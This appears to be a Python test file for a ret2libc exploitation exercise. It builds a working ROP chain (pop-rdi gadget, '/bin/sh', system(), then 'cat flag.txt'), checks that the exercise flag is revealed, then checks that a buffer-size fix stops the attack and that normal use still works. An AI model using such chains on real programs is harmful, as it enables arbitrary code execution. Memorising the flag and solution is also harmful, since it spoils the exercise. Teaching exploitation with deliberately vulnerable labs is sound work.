"""Prove the documented solution (solution.md): the ROP chain reaches its goal,
the documented fix stops it, and normal use still works after it.

Spoilers: the chain, the flag and the fix are exactly the ones documented
in solution.md.
"""
import unittest

from elf import gadget_addr, little_endian, string_addr, symbol_addr
from solution import NativeSolution


class Ret2libcSolution(NativeSolution, unittest.TestCase):
    def test_documented_solution(self):
        binary = self.fetch("ret2libc")
        pop = gadget_addr(binary, b"\x5f\xc3")
        self.assertIsNotNone(pop, "pop rdi; ret gadget not found")
        binsh = string_addr(binary, b"/bin/sh")
        self.assertIsNotNone(binsh, '"/bin/sh" string not found')
        system = symbol_addr(binary, "system")
        self.assertIsNotNone(system, "system() not found")

        chain = (b"A" * 24
                 + little_endian(pop + 1)
                 + little_endian(pop)
                 + little_endian(binsh)
                 + little_endian(system))
        payload = chain.ljust(64, b"B") + b"cat flag.txt"
        attack = {"payload_hex": payload.hex()}

        with self.subTest("the documented attack reaches its documented goal"):
            text = self.shows("You got code execution", "", attack)
            self.assertIn("R0pP4stTh3NX", text)

        with self.subTest("the documented fix stops the same attack"):
            fix = self.shipped("critical.c").replace(
                "read(0, buf, sizeof(struct msg));",
                "read(0, buf, sizeof buf);",
            )
            self.save_fix(fix)

            def stopped():
                return "The program returned normally." in self.page("", attack)

            self.until(stopped, "the fix does not stop the payload")
            self.assertNotIn("R0pP4stTh3NX", self.page("", attack))

        with self.subTest("normal use still works after the fix"):
            text = self.shows("The program returned normally.", "",
                              {"payload_hex": b"short".hex()})
            self.assertIn("ret2libc: ", text)
